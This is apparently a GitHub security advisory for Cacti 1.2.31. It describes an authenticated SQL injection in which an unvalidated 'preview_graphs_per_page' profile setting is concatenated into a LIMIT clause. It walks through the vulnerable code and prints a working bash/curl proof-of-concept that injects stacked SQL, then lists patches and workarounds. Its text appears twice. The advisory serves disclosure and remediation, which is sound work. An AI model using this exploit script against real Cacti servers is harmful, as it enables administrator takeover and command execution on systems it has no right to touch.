---
title: Authenticated SQL injection (stacked queries) via unvalidated profile setting reaching the graph preview LIMIT clause — any "Normal User" can become administrator
author: Somethingwithproof
url: https://github.com/Cacti/cacti/security/advisories/GHSA-5x85-g4vc-gq53
hostname: github.com
description: "### Summary `auth_profile.php?action=update_data` stores the posted `value` **without any validation** for every key of `$settings_user`. The key `preview_graphs_per_page` is later used as the *de..."
sitename: GitHub
date: "2026-11-29"
categories: ['repository:29455529']
fingerprint: b4dbb0db4d03970b
language: en
image: https://opengraph.githubassets.com/1a0ffe66022e8022116706788e7beb8eed07841fca5da96dea69f22ea0d2a311/Cacti/cacti/security/advisories/GHSA-5x85-g4vc-gq53
pagetype: object
filedate: "2026-11-29"
---
    ### Summary

`auth_profile.php?action=update_data` stores the posted `value` **without any validation** for every key of `$settings_user`. The key `preview_graphs_per_page` is later used as the *default* of the `graphs` request variable on the graph preview page, `validate_store_request_vars()` applies defaults **without running the configured filter**, and the value is then concatenated into the `LIMIT` clause of an unprepared query in `get_allowed_graphs()`. Because the PDO connection keeps the driver defaults (emulated prepares, multi-statements enabled), the attacker can append arbitrary SQL statements.

Required privilege: a logged-in user with realm 7 "View Graphs" and realm 20 "Update Profile" — both are part of the default "Normal User" permission set. No non-default configuration is needed. Verified outcome: the attacker grants themselves console realms (full administrator), from where Cacti's intended features (data input methods, plugins, path settings) give OS command execution.

### Details

1. `auth_profile.php:50-56 [50-59]````
case 'update_data':
    $name  = get_nfilter_request_var('name');
    $value = get_nfilter_request_var('value');
    ...
    api_auth_update_user_setting($name, $value);
```
2. `auth_profile.php:214-231 [185-204]` — `api_auth_update_user_setting()`:```
foreach($settings_user as $tab => $settings) {
    if (isset($settings[$name])) {
        db_execute_prepared('REPLACE INTO settings_user (name, value, user_id) VALUES (?, ?, ?)', array($name, $value, $user));
```
The only check is that `$name` is a known setting. The regular form path (`save_user_settings()`, `lib/functions.php:142-161`) resets non-numeric values of numeric settings to their default; this AJAX path has no such step and also skips the `is_view_allowed('graph_settings')` check that `form_save()` performs.
3. `lib/html_graph.php:120-124 [87]` — preview filter definition:`'graphs' => array('filter' => FILTER_VALIDATE_INT, 'pageset' => true, 'default' => read_user_setting('preview_graphs_per_page', 20))`
4. `lib/html_utility.php:720-724 [657-661]` — `validate_store_request_vars()`: when the variable is absent from the request (or `reset=1` cleared the session copy) it executes `set_request_var($variable, $options['default'])`; the default never passes through `FILTER_VALIDATE_INT`.
5. `graph_view.php:590 [487]``$limit = (get_request_var('graphs')*(get_request_var('page')-1)) . ',' . get_request_var('graphs');`
PHP's leading-numeric arithmetic evaluates `"10;DO SLEEP(4)" * 0` to `0` (only a warning, which `CactiErrorHandler` logs and continues), so `$limit` becomes `0,10;DO SLEEP(4)`.
6. `lib/auth.php:1517-1518 → 1554-1566 [1477-1478, 1526]` — `get_allowed_graphs()`:```
$sql_limit = "LIMIT $sql_limit";
...
$graphs = db_fetch_assoc("SELECT ... $sql_where $sql_order $sql_limit");
```
Not a prepared call; the string reaches `$db_conn->prepare()` unchanged.
7. `lib/database.php:60-104` — the connection sets neither `PDO::ATTR_EMULATE_PREPARES = false` nor `PDO::MYSQL_ATTR_MULTI_STATEMENTS = false`, so the appended statement is executed by the server.

### Proof of concept

Self-contained reproduction script (bash + curl). It runs the timing test only and restores the setting afterwards:

```
#!/usr/bin/env bash
# Usage: poc_limit_sqli.sh <base_url e.g. http://host/cacti> <user> <pass> [sql]
# <user> needs only realms 7 (View Graphs) and 20 (Update Profile).
set -euo pipefail
B=${1:?base url}; U=${2:?user}; P=${3:?pass}; SQL=${4:-"DO SLEEP(4)"}
CJ=$(mktemp); trap 'rm -f "$CJ"' EXIT
login() {
	rm -f "$CJ"; local tok
	tok=$(curl -s -c "$CJ" -b "$CJ" "$B/index.php" | grep -o "name='__csrf_magic' value=\"[^\"]*\"" | head -1 | sed "s/.*value=\"//;s/\"$//")
	curl -s -c "$CJ" -b "$CJ" -o /dev/null --data-urlencode "action=login" --data-urlencode "login_username=$U" \
		--data-urlencode "login_password=$P" --data-urlencode "__csrf_magic=$tok" "$B/index.php"
}
login
TOK=$(curl -s -b "$CJ" "$B/auth_profile.php?tab=general" | grep -o "name='__csrf_magic' value=\"[^\"]*\"" | head -1 | sed "s/.*value=\"//;s/\"$//")
[ -n "$TOK" ] || { echo "no CSRF token from auth_profile.php (login failed or no realm 20)"; exit 1; }
# 1. store the payload as the per-user preview "graphs per page" setting (unvalidated)
curl -s -b "$CJ" -c "$CJ" -o /dev/null -w "update_data -> HTTP %{http_code}\n" \
	--data-urlencode "name=preview_graphs_per_page" --data-urlencode "value=10;$SQL" \
	--data-urlencode "__csrf_magic=$TOK" "$B/auth_profile.php?tab=general&action=update_data"
# 2. new session so the setting is used as the filter default, then trigger the preview query
login
curl -s -b "$CJ" -o /dev/null -w "preview -> HTTP %{http_code} in %{time_total}s (>=4s means the injected statement ran)\n" \
	"$B/graph_view.php?action=preview&header=false&reset=1"
# 3. restore a sane value
TOK=$(curl -s -b "$CJ" "$B/auth_profile.php?tab=general" | grep -o "name='__csrf_magic' value=\"[^\"]*\"" | head -1 | sed "s/.*value=\"//;s/\"$//")
curl -s -b "$CJ" -o /dev/null --data-urlencode "name=preview_graphs_per_page" --data-urlencode "value=20" \
	--data-urlencode "__csrf_magic=$TOK" "$B/auth_profile.php?tab=general&action=update_data"
echo "setting restored to 20"
```
Observed output against 1.2.31: `update_data -> HTTP 200`, `preview -> HTTP 200 in 4.041552s`.

### Impact

Any authenticated user holding the default "Normal User" permissions obtains read/write access to the entire Cacti database as the application DB user. This yields administrator takeover and, through intended administrative features, remote command execution on the Cacti server. No special configuration is required.

### Proposed 1.2.31 maintenance patch

[#9013](https://github.com/Cacti/cacti/pull/9013)

The patch applies to the 1.2.31 release tag and is under review.


## Maintainer Remediation & Patch Information (2026-11-28)

### Status & Patches

This vulnerability is **patched** on the `1.2.31`, `1.2.x`, and `develop` branches and will be included in the **`1.2.32`** release:

- **Cacti `1.2.31` maintenance patch (PR [#9013](https://github.com/Cacti/cacti/pull/9013)):**
- **Cacti `1.2.x` defense-in-depth patch (PR [#9014](https://github.com/Cacti/cacti/pull/9014)):**
- **Cacti `develop` (`1.3.0`) patch (PR [#9015](https://github.com/Cacti/cacti/pull/9015), building on PR [#7732](https://github.com/Cacti/cacti/pull/7732) / `ae54a2a55`):**

### Applying the Patch to Cacti 1.2.31 Before 1.2.32 Ships

curl -fsSLO https://github.com/Cacti/cacti/commit/8910e2aa42bf30d313bdce91c562cb377f3442eb.patch
cd /path/to/cacti
patch -p1 \< /path/to/8910e2aa42bf30d313bdce91c562cb377f3442eb.patch

### Immediate Workarounds

1. **Disable Guest Access:** Set **Guest User** to *No User* under **Console -> Configuration -> Settings -> Authentication**. Disabling the Guest account blocks unauthenticated exploitation (including the publicly disclosed "4HTTP2ROOT" / "4HTTP2SHELL" exploit chain).
2. **Restrict Profile Settings & Network Exposure:** Restrict the Cacti web interface behind a VPN or allowlist and limit untrusted accounts with **Update Profile** (realm 20) access until patched or upgraded to `1.2.32`.
3. **Inspect Stored Settings:** Check the `settings_user` table for non-numeric values stored in numeric preferences (`preview_graphs_per_page`, `treeview_graphs_per_page`, `realtime_interval`, `min_tree_width`, `max_tree_width`, `page_refresh`).

### Acknowledgements

Full reporter credit belongs to `@amdadulbari` for privately reporting this vulnerability on 2026-11-19. An independent public disclosure ("4HTTP2ROOT" / "4HTTP2SHELL") subsequently chained this user-setting validation flaw with Guest access and realtime graph handling in late November 2026.

## Summary

`auth_profile.php?action=update_data` stores the posted `value` **without any validation** for every key of `$settings_user`. The key `preview_graphs_per_page` is later used as the *default* of the `graphs` request variable on the graph preview page, `validate_store_request_vars()` applies defaults **without running the configured filter**, and the value is then concatenated into the `LIMIT` clause of an unprepared query in `get_allowed_graphs()`. Because the PDO connection keeps the driver defaults (emulated prepares, multi-statements enabled), the attacker can append arbitrary SQL statements.

Required privilege: a logged-in user with realm 7 "View Graphs" and realm 20 "Update Profile" — both are part of the default "Normal User" permission set. No non-default configuration is needed. Verified outcome: the attacker grants themselves console realms (full administrator), from where Cacti's intended features (data input methods, plugins, path settings) give OS command execution.

## Details

`auth_profile.php:50-56 [50-59]``auth_profile.php:214-231 [185-204]`—`api_auth_update_user_setting()`:`$name`is a known setting. The regular form path (`save_user_settings()`,`lib/functions.php:142-161`) resets non-numeric values of numeric settings to their default; this AJAX path has no such step and also skips the`is_view_allowed('graph_settings')`check that`form_save()`performs.`lib/html_graph.php:120-124 [87]`— preview filter definition:`lib/html_utility.php:720-724 [657-661]`—`validate_store_request_vars()`: when the variable is absent from the request (or`reset=1`cleared the session copy) it executes`set_request_var($variable, $options['default'])`; the default never passes through`FILTER_VALIDATE_INT`.`graph_view.php:590 [487]``"10;DO SLEEP(4)" * 0`to`0`(only a warning, which`CactiErrorHandler`logs and continues), so`$limit`becomes`0,10;DO SLEEP(4)`.`lib/auth.php:1517-1518 → 1554-1566 [1477-1478, 1526]`—`get_allowed_graphs()`:`$db_conn->prepare()`unchanged.`lib/database.php:60-104`— the connection sets neither`PDO::ATTR_EMULATE_PREPARES = false`nor`PDO::MYSQL_ATTR_MULTI_STATEMENTS = false`, so the appended statement is executed by the server.
## Proof of concept

Self-contained reproduction script (bash + curl). It runs the timing test only and restores the setting afterwards:

Observed output against 1.2.31: `update_data -> HTTP 200`, `preview -> HTTP 200 in 4.041552s`.

## Impact

Any authenticated user holding the default "Normal User" permissions obtains read/write access to the entire Cacti database as the application DB user. This yields administrator takeover and, through intended administrative features, remote command execution on the Cacti server. No special configuration is required.

## Proposed 1.2.31 maintenance patch

#9013

The patch applies to the 1.2.31 release tag and is under review.

## Maintainer Remediation & Patch Information (2026-11-28)

## Status & Patches

This vulnerability is **patched** on the `1.2.31`, `1.2.x`, and `develop` branches and will be included in the **`1.2.32`** release:

Cacti`1.2.31` maintenance patch (PR #9013):8910e2a`.patch`: https://github.com/Cacti/cacti/commit/8910e2aa42bf30d313bdce91c562cb377f3442eb.patchCacti`1.2.x` defense-in-depth patch (PR #9014):49fd19b`.patch`: https://github.com/Cacti/cacti/commit/49fd19b5eb81c550225a6a3475c6f10384be37dc.patchCacti`develop` (`1.3.0`) patch (PR #9015, building on PR #7732 / `ae54a2a55`):e23470d`.patch`: https://github.com/Cacti/cacti/commit/e23470d817222387f3441139e014ad21135b171e.patch
## Applying the Patch to Cacti 1.2.31 Before 1.2.32 Ships

## Immediate Workarounds

Disable Guest Access:SetGuest UsertoNo UserunderConsole -> Configuration -> Settings -> Authentication. Disabling the Guest account blocks unauthenticated exploitation (including the publicly disclosed "4HTTP2ROOT" / "4HTTP2SHELL" exploit chain).Restrict Profile Settings & Network Exposure:Restrict the Cacti web interface behind a VPN or allowlist and limit untrusted accounts withUpdate Profile(realm 20) access until patched or upgraded to`1.2.32`.Inspect Stored Settings:Check the`settings_user`table for non-numeric values stored in numeric preferences (`preview_graphs_per_page`,`treeview_graphs_per_page`,`realtime_interval`,`min_tree_width`,`max_tree_width`,`page_refresh`).
## Acknowledgements

Full reporter credit belongs to `@amdadulbari` for privately reporting this vulnerability on 2026-11-19. An independent public disclosure ("4HTTP2ROOT" / "4HTTP2SHELL") subsequently chained this user-setting validation flaw with Guest access and realtime graph handling in late November 2026.
